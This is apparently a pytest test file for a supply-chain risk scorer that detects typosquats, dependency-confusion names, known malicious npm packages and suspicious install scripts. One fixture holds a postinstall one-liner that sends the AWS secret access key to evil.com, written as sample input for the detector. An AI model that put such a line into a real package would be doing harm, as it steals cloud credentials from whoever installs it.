from __future__ import annotations
import os
import sys
import pytest
from fastapi.testclient import TestClient

current_dir = os.path.dirname(os.path.abspath(__file__))
parent_dir = os.path.dirname(current_dir)
if parent_dir not in sys.path:
    sys.path.insert(0, parent_dir)

from scorer.engine import DependencyRiskEngine
from scorer.models import InstallScripts, PackageQuery, SBOMScoreRequest
from scorer.typosquat import TyposquatDetector, damerau_levenshtein
from scorer.confusion import DependencyConfusionDetector
from scorer.static_analysis import ScriptStaticAnalyzer
from api.main import app


@pytest.fixture
def engine():
    return DependencyRiskEngine()


@pytest.fixture
def client():
    return TestClient(app)


def test_damerau_levenshtein_distance():
    assert damerau_levenshtein("lodash", "lodash") == 0
    assert damerau_levenshtein("lod-ash", "lodash") == 1
    assert damerau_levenshtein("requsts", "requests") == 1
    assert damerau_levenshtein("reac", "react") == 1


def test_typosquat_detection():
    detector = TyposquatDetector()
    factors = detector.analyze("lod-ash", "npm")
    assert any(f.name == "separator_trick" for f in factors)

    factors = detector.analyze("requsts", "pypi")
    assert any("damerau_levenshtein" in f.name for f in factors)


def test_dependency_confusion():
    detector = DependencyConfusionDetector()
    factors = detector.analyze("byteaegis-auth-token", version="99.0.0", ecosystem="npm")
    assert any(f.name == "internal_naming_pattern" for f in factors)
    assert any(f.name == "inflated_version_number" for f in factors)


def test_static_analysis_credentials_and_network():
    analyzer = ScriptStaticAnalyzer()
    scripts = InstallScripts(
        postinstall="node -e 'require(\"http\").get(\"http://evil.com/?k=\"+process.env.AWS_SECRET_ACCESS_KEY)'"
    )
    factors = analyzer.analyze(scripts)
    assert any("credential_exfiltration" in f.name for f in factors)
    assert any("outbound_network" in f.name for f in factors)


def test_engine_package_scoring_and_hard_gate(engine):
    # Legitimate clean package
    clean_pkg = PackageQuery(name="react", ecosystem="npm")
    clean_score = engine.score_package(clean_pkg)
    assert clean_score.score == 0
    assert clean_score.risk_level == "LOW"
    assert not clean_score.is_malicious

    # Known malicious package
    mal_pkg = PackageQuery(name="crossenv", ecosystem="npm")
    mal_score = engine.score_package(mal_pkg)
    assert mal_score.score == 100
    assert mal_score.is_malicious
    assert mal_score.hard_gate_triggered


def test_engine_sbom_scoring(engine):
    req = SBOMScoreRequest(
        components=[
            PackageQuery(name="react", ecosystem="npm"),
            PackageQuery(name="lodash", ecosystem="npm"),
            PackageQuery(name="crossenv", ecosystem="npm"),
        ],
        risk_threshold=65,
    )
    resp = engine.score_sbom(req)
    assert resp.overall_risk_score == 100
    assert resp.has_malicious_packages
    assert resp.verdict == "deny"
    assert resp.component_count == 3
    assert resp.flagged_packages_count >= 1


def test_fastapi_endpoints(client):
    # Test healthz
    r = client.get("/healthz")
    assert r.status_code == 200
    assert r.json()["status"] == "healthy"

    # Test /score/package
    r = client.post("/score/package", json={"name": "lod-ash", "ecosystem": "npm"})
    assert r.status_code == 200
    data = r.json()
    assert data["score"] >= 80

    # Test /score/sbom
    sbom_payload = {
        "components": [
            {"name": "lodash", "ecosystem": "npm"},
            {"name": "express", "ecosystem": "npm"},
        ],
        "risk_threshold": 65,
    }
    r = client.post("/score/sbom", json=sbom_payload)
    assert r.status_code == 200
    data = r.json()
    assert data["verdict"] == "allow"
    assert data["overall_risk_score"] == 0

    # Test /readyz
    r = client.get("/readyz")
    assert r.status_code == 200
    assert r.json()["status"] == "ready"


def test_homoglyph_and_ast_and_entropy_detection(engine):
    # Homoglyph substitution: 1odash -> lodash
    detector = TyposquatDetector()
    factors = detector.analyze("1odash", "npm")
    assert any(f.name == "homoglyph_substitution" for f in factors)

    # Python setup.py AST network import + high-entropy blob
    analyzer = ScriptStaticAnalyzer()
    high_entropy_blob = "aB3dE7gH9jK2mN5pQ8rS1tU4vW6xY0zA2bC4dE6fG8hJ0kL2mN4pQ6rS8tU0"
    scripts = InstallScripts(
        setup_py=f"import socket\nSECRET = '{high_entropy_blob}'\n"
    )
    script_factors = analyzer.analyze(scripts)
    assert any(f.name == "setup_py_network_import" for f in script_factors)
    assert any(f.name == "setup_py_high_entropy_blob" for f in script_factors)

    pkg_res = engine.score_package(PackageQuery(name="1odash", ecosystem="npm", scripts=scripts))
    assert pkg_res.score >= 85
    assert pkg_res.hard_gate_triggered


def test_osv_snapshot_lookup_separated_from_heuristics(engine):
    assert len(engine.osv_malicious) > 0
    sample_key, sample_entry = next(iter(engine.osv_malicious.items()))
    eco, pkg_name = sample_key.split(":", 1)
    q = PackageQuery(name=pkg_name, ecosystem=eco)

    assert engine.lookup_known_malicious(q) is not None
    with_lookup = engine.score_package(q, include_known_malicious=True)
    assert with_lookup.is_malicious
    assert with_lookup.score == 100
    assert any(f.category == "known_malicious" for f in with_lookup.factors)

    heur_only = engine.score_package(q, include_known_malicious=False)
    assert all(f.category != "known_malicious" for f in heur_only.factors)
